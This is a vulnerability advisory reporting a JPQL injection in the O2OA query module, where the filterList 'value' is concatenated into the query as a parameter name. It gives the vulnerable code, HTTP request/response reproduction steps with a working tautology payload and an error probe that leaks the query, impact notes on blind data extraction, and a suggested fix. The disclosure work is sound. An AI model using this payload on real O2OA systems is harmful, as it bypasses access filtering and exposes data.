# JPQL injection through the statement `filterList` value in O2OA (query module)

- Reporter: rockmelodies (rockysocket@gmail.com)
- Date: 2026-12-03
- Vendor: O2OA (o2oa/o2oa)
- Tested: O2OA 9.5.4 (official `o2oa/o2server:latest` image); source reviewed at HEAD `8ef0c45` (v10.0), same code path
- Class: CWE-89 SQL/JPQL Injection
- CVSS 3.1: 6.5 `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

## 1. Summary

The data-center statement executor builds the additional WHERE clause from the client-supplied `filterList`. For each entry, the `path` is regex-validated and `comparison` is mapped from an enum, but `value` is used as the **parameter name** and is inserted into the SQL/JPQL text after a `:` with only whitespace removed:

```java
builder.append(pathWithFromAlias(entry.path, fromAlias))
       .append(TEXT_SPACE).append(comparison(entry))
       .append(TEXT_SPACE).append(TEXT_COLON).append(parameterName(entry.value));

private String parameterName(String value) {
    value = StringUtils.deleteWhitespace(value);   // no syntax validation
    return value;
}
```

`ExecuteTarget` later rewrites named parameters `:name` to `?n` with `StringUtils.replaceOnce`, so the injected text after the parameter name remains in the query. A `value` such as `t1)or(1=1)or(1=1` turns the statement's own filter into a tautology.

This is a different injection point from the two already-public O2OA reports: #204 concerns a designer-authored `${parameter}` template in the statement body, and #199 concerns the dynamic-table row-select endpoints. Here the attacker controls the filter *parameter name* of any published statement they are allowed to execute.

## 2. Reproduction (real instance, official Docker image, 9.5.4)

Setup for the demo: `xadmin` creates query `pocquery`, a dynamic table `poctable4` with a row `t1="AFTER"`, and a published statement:

```
select o from com.x.query.dynamic.entity.poctable4 o where o.t1 = :t1
```

`pocuser` is an ordinary user (`tokenType=user`, `roleList=[]`, `identityList=[]`); the statement has no `executePersonList`, so it is executable by every logged-in user.

```
# 1) baseline: the statement returns the row
POST /x_query_assemble_surface/jaxrs/statement/pocstmt/execute/page/1/size/10
{"parameter":{"t1":"AFTER"},"filterList":[]}
=> {"type":"success","data":[{"t1":"AFTER",...}],"size":1}

# 2) normal filter: parameter t1=NOPE, filter value is the parameter name "t1"
POST .../execute/page/1/size/10
{"parameter":{"t1":"NOPE"},
 "filterList":[{"logic":"and","path":"t1","comparison":"equals",
                "formatType":"textValue","value":"t1"}]}
=> {"type":"success","data":[],"size":0}

# 3) malformed probe leaks the concatenated JPQL
{"filterList":[{"value":"t1)or(1=1)or(1", ...}]}
=> {"type":"error","message":"... while parsing JPQL
    \"SELECT o FROM com.x.query.dynamic.entity.poctable4 o
      WHERE (o.t1 = ?1) AND (o.t1 = ?2) OR (1 = 1) OR (1)\""}

# 4) valid injection: the same filter now returns the row it was supposed to hide
{"filterList":[{"value":"t1)or(1=1)or(1=1", ...}]}
=> {"type":"success","data":[{"t1":"AFTER",...}],"size":1}
```

Figures 3 and 4 are the real session and the source excerpt.

## 3. Impact

- Bypass the statement's own filtering: rows that the statement is supposed to hide (for example by owner, tenant or status) are returned to the caller.
- Because the injected predicate is JPQL, an attacker can add further conditions/subqueries supported by the persistence provider to test and extract data reachable through the statement's entity, i.e. a boolean-based blind read beyond the statement's intended scope.
- Precondition: an authenticated account and a published statement the account may execute (the default `executePersonList` is empty, so this is usually every logged-in user).

## 4. Suggested fix

1. Treat `filterList.value` as a parameter name only: validate it against `^[A-Za-z_][A-Za-z0-9_]*$` and reject anything else, or resolve it against the statement's declared parameter map.
2. Do not build SQL/JPQL text from client strings at all: bind the value with `setParameter`, and construct the comparison through the parser's AST rather than by string concatenation.
3. Keep the existing `path` regex and enum mapping as the model for the other fields.

## 5. Disclosure

Reported to the vendor through the o2oa/o2oa issue tracker (no SECURITY.md, private vulnerability reporting disabled). A VulDB entry is filed for CVE assignment. The reproduction environment is a local Docker container; the terminal transcript and request/response pairs are included.